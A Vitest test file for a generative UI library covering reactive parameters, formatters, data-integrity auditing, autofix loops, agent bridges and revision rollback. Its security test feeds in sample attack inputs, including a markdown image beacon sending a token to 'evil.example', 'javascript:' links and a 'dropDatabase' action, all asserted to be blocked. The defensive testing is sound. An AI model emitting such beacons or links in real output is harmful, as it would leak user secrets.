import { cleanup, fireEvent, render, waitFor } from '@testing-library/svelte';
import { afterEach, describe, expect, it, vi } from 'vitest';
import LiveOpenUISurfaceBridge from './components/LiveOpenUISurfaceBridge.svelte';
import {
  areChartDataRefsResolved,
  auditOpenUIDataIntegrity,
  buildMcpAppSandboxDescriptor,
  createBidirectionalA2UIBridge,
  createIncrementalOpenUISurfaceStream,
  createOpenUIComputedCall,
  createOpenUIFunctionRegistry,
  createOpenUIRevisionStack,
  createOpenUITernary,
  defineOpenUIFunction,
  enforceRuntimeActionSlotAllowlist,
  evaluateOpenUIValue,
  mergeOpenUIStatements,
  parseReactiveOpenUISurface,
  resolveSurfaceInteractionParamPatch,
  runBoundedOpenUIAutofix,
  sanitizeOpenUIMarkdownUrls,
  sanitizeOpenUIUrl,
  splitMcpAppsToolPayload,
} from './openui.js';
import { createRichSurfaceCatalog } from './rich.js';
import type { SurfacePolicy } from './types.js';

const POLICY: SurfacePolicy = {
  resources: {
    orders: {
      readFields: ['id', 'customer', 'amount', 'status', 'region'],
      filterFields: ['status', 'region'],
      sortFields: ['amount'],
      maxPageSize: 50,
    },
  },
};

afterEach(() => {
  cleanup();
});

describe('Horizon-6 P0 & P1 — OpenUI v1 Reactivity, Multi-Line Ternaries, Security Guardrails, Bidirectional A2UI/MCP Apps & Revision Stack', () => {
  it('supports $var = literal shorthand, OnSelect cross-widget filtering with toggleOnRepeat reset, and multi-line ternary dual-branch compilation', () => {
    const catalog = createRichSurfaceCatalog();
    const program = [
      'root = Surface("cross_filter_board", "Cross Filter Board", [q_orders], [tbl_main, card_region])',
      '$selectedRegion = "APAC"',
      '$highValueMode = false',
      'q_orders = Query("orders", {"region": "$selectedRegion"}, {"pageSize": 20})',
      'tbl_main = ResourceTable("tbl_orders", {"title": "Orders", "columns": [{"field": "id", "label": "ID"}, {"field": "region", "label": "Region"}]}, "q_orders", 8)',
      'sel1 = OnSelect("tbl_orders", "region", "$selectedRegion")',
      'card_region = $selectedRegion == "APAC"',
      '  ? Metric("m_apac", "APAC Selected", "number", null, "q_orders:/total", 4)',
      '  : Metric("m_other", "Other Region", "number", null, "q_orders:/total", 4)',
    ].join('\n');

    const parsed = parseReactiveOpenUISurface(program, { catalog, policy: POLICY });

    expect(parsed.paramBindings.params).toEqual([
      { name: 'selectedRegion', kind: 'string', defaultValue: 'APAC' },
      { name: 'highValueMode', kind: 'boolean', defaultValue: false },
    ]);
    expect(parsed.paramBindings.actions?.[0]).toMatchObject({
      widgetId: 'tbl_orders',
      event: 'select-record',
      paramMap: { region: 'selectedRegion' },
      toggleOnRepeat: true,
    });
    // Both ternary branches compile cleanly into visibleWhen-guarded widgets without truncation
    expect(parsed.spec.widgets.map((w) => w.id)).toEqual(['tbl_orders', 'm_apac', 'm_other']);
    expect(parsed.spec.widgets[1]?.visibleWhen).toEqual({ param: 'selectedRegion', operator: 'eq', value: 'APAC' });
    expect(parsed.spec.widgets[2]?.visibleWhen).toEqual({ param: 'selectedRegion', operator: 'neq', value: 'APAC' });

    // Multi-turn mergeOpenUIStatements preserves multi-line ternary statements intact
    const merged = mergeOpenUIStatements(program, '$selectedRegion = "EMEA"');
    expect(merged.mergedProgram).toContain('? Metric("m_apac"');
    expect(merged.mergedProgram).toContain(': Metric("m_other"');
    expect(merged.updatedIdentifiers).toContain('$selectedRegion');

    // Selecting a new region updates $selectedRegion; clicking the same region toggles back to default!
    const initialParams = { selectedRegion: 'APAC', highValueMode: false };
    const firstPatch = resolveSurfaceInteractionParamPatch(
      parsed.paramBindings,
      { surfaceId: 'cross_filter_board', widgetId: 'tbl_orders', type: 'select-record', record: { region: 'EMEA' } },
      initialParams,
    );
    expect(firstPatch).toEqual({ selectedRegion: 'EMEA' });
    const afterFirstClick = { ...initialParams, ...firstPatch };

    const repeatPatch = resolveSurfaceInteractionParamPatch(
      parsed.paramBindings,
      { surfaceId: 'cross_filter_board', widgetId: 'tbl_orders', type: 'select-record', record: { region: 'EMEA' } },
      afterFirstClick,
    );
    expect(repeatPatch).toEqual({ selectedRegion: 'APAC' });
  });

  it('evaluates @Each, @First, @Last, zero-eval ternary expressions, and custom defineOpenUIFunction formatters', () => {
    const rows = [
      { id: '1', customer: 'Alpha', amount: 1250.5 },
      { id: '2', customer: 'Bravo', amount: 3400 },
    ];
    const registry = createOpenUIFunctionRegistry().extend([
      defineOpenUIFunction({
        name: '@MaskCustomer',
        fn: (args) => `${String(args[0] ?? '').slice(0, 2)}***`,
      }),
    ]);

    const ctx = {
      data: { orders: rows },
      params: { vip: true },
      functionRegistry: registry,
    };

    expect(evaluateOpenUIValue(createOpenUIComputedCall('@First', ['orders', 'customer']), ctx)).toBe('Alpha');
    expect(evaluateOpenUIValue(createOpenUIComputedCall('@Last', ['orders', 'amount']), ctx)).toBe(3400);

    const mapped = evaluateOpenUIValue(
      createOpenUIComputedCall('@Each', [
        'orders',
        'row',
        createOpenUIComputedCall('@Concat', [
          createOpenUIComputedCall('@MaskCustomer', ['row.customer']),
          ': ',
          createOpenUIComputedCall('@FormatCurrency', ['row.amount', 'USD', 'en-US']),
        ]),
      ]),
      ctx,
    );
    expect(mapped).toEqual(['Al***: $1,250.50', 'Br***: $3,400.00']);

    expect(evaluateOpenUIValue(createOpenUIComputedCall('@FormatPercent', [0.384, 1]), ctx)).toBe('38.4%');
    expect(evaluateOpenUIValue(createOpenUIComputedCall('@Coalesce', ['', null, 'fallback']), ctx)).toBe('fallback');
    expect(evaluateOpenUIValue(createOpenUITernary('$vip', 'Priority Tier', 'Standard Tier'), ctx)).toBe('Priority Tier');
  });

  it('enforces runtime action slot allowlists, blocks Markdown image exfiltration beacons, audits numerical data integrity, and runs bounded autofix', async () => {
    // 1. URL & Markdown image beacon sanitization
    expect(sanitizeOpenUIUrl('javascript:alert(1)').ok).toBe(false);
    expect(sanitizeOpenUIUrl('//attacker.example/steal').ok).toBe(false);
    expect(
      sanitizeOpenUIUrl('https://trusted.example/report', { allowedOrigins: ['https://trusted.example'] }),
    ).toMatchObject({ ok: true, rel: 'noopener noreferrer' });

    const scrubbed = sanitizeOpenUIMarkdownUrls(
      'Summary ![beacon](https://evil.example/exfil?token=secret) and [Click](javascript:evil()) plus ![ok](/assets/logo.png)',
    );
    expect(scrubbed.strippedImageBeacons).toEqual(['https://evil.example/exfil?token=secret']);
    expect(scrubbed.strippedUnsafeLinks).toEqual(['javascript:evil()']);
    expect(scrubbed.markdown).toContain('[Image blocked: beacon]');
    expect(scrubbed.markdown).toContain('![ok](/assets/logo.png)');
    expect(scrubbed.markdown).not.toContain('javascript:');

    // 2. Runtime restricted action slot enforcement
    const slotVerdictDenied = enforceRuntimeActionSlotAllowlist(
      'onRowSelect',
      { slotName: 'onRowSelect', allowedActions: ['@Set'] },
      [{ __openuiAction: true, action: '@Run', args: ['dropDatabase'] }],
    );
    expect(slotVerdictDenied.ok).toBe(false);

    const slotVerdictUrlBlocked = enforceRuntimeActionSlotAllowlist(
      'onNavigate',
      { slotName: 'onNavigate', allowedActions: ['@OpenUrl'], allowedUrlOrigins: ['https://console.example.com'] },
      [{ __openuiAction: true, action: '@OpenUrl', args: ['https://phishing.example.org'] }],
    );
    expect(slotVerdictUrlBlocked.ok).toBe(false);

    // 3. Numerical Data-Integrity Auditor
    const catalog = createRichSurfaceCatalog();
    const honestSpec = parseReactiveOpenUISurface(
      'root = Surface("s1", "Q2 Summary", [], [c1])\nc1 = Callout("c1", {"title": "Total 400 across 2 orders", "body": "Average is 200"})',
      { catalog, policy: POLICY },
    ).spec;
    const honestAudit = auditOpenUIDataIntegrity(honestSpec, {
      sourceData: { orders: [{ amount: 150 }, { amount: 250 }] },
    });
    expect(honestAudit.ok).toBe(true);
    expect(honestAudit.integrityScore).toBe(1);

    const hallucinatedSpec = parseReactiveOpenUISurface(
      'root = Surface("s2", "Q2 Summary", [], [c1])\nc1 = Callout("c1", {"title": "Revenue reached 99999", "body": "Verified 400"})',
      { catalog, policy: POLICY },
    ).spec;
    const failedAudit = auditOpenUIDataIntegrity(hallucinatedSpec, {
      sourceData: { orders: [{ amount: 150 }, { amount: 250 }] },
    });
    expect(failedAudit.ok).toBe(false);
    expect(failedAudit.ungroundedClaims[0]?.claimedNumber).toBe(99999);

    // 4. Bounded Autofix Loop (clamped to <= 2 repair calls)
    const repairSpy = vi.fn(async (_broken: string, _errs: readonly string[], attempt: number) =>
      attempt === 2
        ? 'root = Surface("fixed", "Fixed", [], [c1])\nc1 = Callout("c1", {"title": "Clean", "body": "OK"})'
        : 'still_broken = UnknownWidget("x")',
    );
    const autofixed = await runBoundedOpenUIAutofix('broken = UnknownWidget("x")', {
      catalog,
      validateProgram: (prog) => {
        try {
          parseReactiveOpenUISurface(prog, { catalog, policy: POLICY });
          return [];
        } catch (err) {
          return [err instanceof Error ? err.message : String(err)];
        }
      },
      repairWithModel: repairSpy,
      maxAttempts: 5, // must clamp internally to max 2
    });
    expect(autofixed.status).toBe('fixed_by_repair');
    expect(autofixed.attemptsUsed).toBe(2);
    expect(repairSpy).toHaveBeenCalledTimes(2);
  });

  it('Syncs bidirectional A2UI v0.9 updateDataModel/userAction, splits MCP Apps SEP-1865 payloads, gates streaming chart flicker, and rolls back revisions', async () => {
    const catalog = createRichSurfaceCatalog();

    // 1. Streaming chart anti-flicker gate
    const stream = createIncrementalOpenUISurfaceStream({ catalog, policy: POLICY });
    const midSnap = stream.push(
      'root = Surface("chart_s", "Chart Stream", [q_sales], [ch1])\nch1 = BarChart("ch_rev", {"title":"Sales","labelField":"region","valueField":"amount"}, "q_sales", 12)\n',
    );
    // Source q_sales has not arrived yet -> chartDataRefsResolved must be false
    expect(areChartDataRefsResolved(midSnap.spec, midSnap.unresolvedRefs)).toBe(false);
    stream.push('q_sales = Query("orders", {}, {"pageSize": 10})\n');
    const finalSnap = stream.finish();
    expect(finalSnap.chartDataRefsResolved).toBe(true);

    // 2. Bidirectional A2UI v0.9 bridge + allowedCallers ACL
    const a2uiBridge = createBidirectionalA2UIBridge({
      surfaceId: 'ops_surface',
      functions: [
        {
          name: 'highlightRow',
          allowedCallers: 'rendererOnly',
          handler: (args) => `highlighted:${String(args['id'] ?? '')}`,
        },
      ],
    });
    expect(a2uiBridge.invokeFunction('highlightRow', 'agent', { id: '42' })).toMatchObject({
      ok: false,
      code: 'ACCESS_DENIED',
    });
    expect(a2uiBridge.invokeFunction('highlightRow', 'renderer', { id: '42' })).toEqual({
      ok: true,
      value: 'highlighted:42',
    });
    const processed = a2uiBridge.processEnvelope({
      version: '0.9',
      type: 'updateDataModel',
      surfaceId: 'ops_surface',
      operations: [
        { op: 'add', path: '/params/region', value: 'EMEA' },
        { op: 'add', path: '/params/limit', value: 20 },
      ],
    });
    expect(processed.paramPatch).toEqual({ region: 'EMEA', limit: 20 });
    const outbound = a2uiBridge.dispatchUserAction({
      widgetId: 'btn_approve',
      actionName: 'approveBatch',
      contextPaths: { selectedRegion: '/params/region' },
      literalContext: { batchId: 'b-42' },
      sendDataModel: true,
    });
    expect(outbound.context).toEqual({ batchId: 'b-42', selectedRegion: 'EMEA' });
    expect(outbound.dataModel).toEqual({ params: { region: 'EMEA', limit: 20 } });

    // 3. MCP Apps SEP-1865 payload splitter + CSP ui:// sandbox descriptor
    const split = splitMcpAppsToolPayload(
      'orders',
      Array.from({ length: 50 }, (_, idx) => ({ id: idx + 1, amount: (idx + 1) * 100 })),
      { uiResourceUri: 'ui://svadmin/orders-inspector', summaryFields: ['id', 'amount'] },
    );
    expect(split._meta?.ui?.resourceUri).toBe('ui://svadmin/orders-inspector');
    expect(JSON.stringify(split.content).length).toBeLessThan(JSON.stringify(split.structuredContent).length * 0.3);
    const sandbox = buildMcpAppSandboxDescriptor('ui://svadmin/orders-inspector');
    expect(sandbox.cspHeader).toContain("default-src 'none'");
    expect(sandbox.sandboxAttr).toBe('allow-scripts');

    // 4. Artifact Revision Stack & LiveOpenUISurfaceBridge rollback UI
    const revStack = createOpenUIRevisionStack('root = Surface("rev_demo", "Rev 1", [], [c1])\n$region = "APAC"\nc1 = Callout("c1", {"title": "V1", "body": "First"})');
    revStack.commitDelta('c1 = Callout("c1", {"title": "V2", "body": "Second"})', { params: { region: 'EMEA' } });
    expect(revStack.getHistory()).toHaveLength(2);
    const rolled = revStack.rollbackTo(1, { preserveCurrentDrafts: true });
    expect(rolled?.program).toContain('"V1"');
    // User's $region selection ("EMEA") is preserved across visual layout rollback!
    expect(rolled?.savedParams['region']).toBe('EMEA');

    const dslV1 = 'root = Surface("live_rev", "Live Rev V1", [], [c1])\nc1 = Callout("c1", {"title": "Initial Layout", "body": "Step 1"})';
    const dslV2 = 'root = Surface("live_rev", "Live Rev V2", [], [c1])\nc1 = Callout("c1", {"title": "Patched Layout", "body": "Step 2"})';
    const view = render(LiveOpenUISurfaceBridge, {
      props: { catalog, policy: POLICY, dsl: dslV1, streaming: false },
    });
    await view.rerender({ catalog, policy: POLICY, dsl: dslV2, streaming: false });

    await waitFor(() => {
      expect(view.getByTestId('live-openui-revision-bar')).toBeTruthy();
      expect(view.container.textContent).toContain('Patched Layout');
    });
    await fireEvent.click(view.getByTestId('live-openui-rev-1'));
    await waitFor(() => {
      expect(view.container.textContent).toContain('Initial Layout');
    });
  });
});
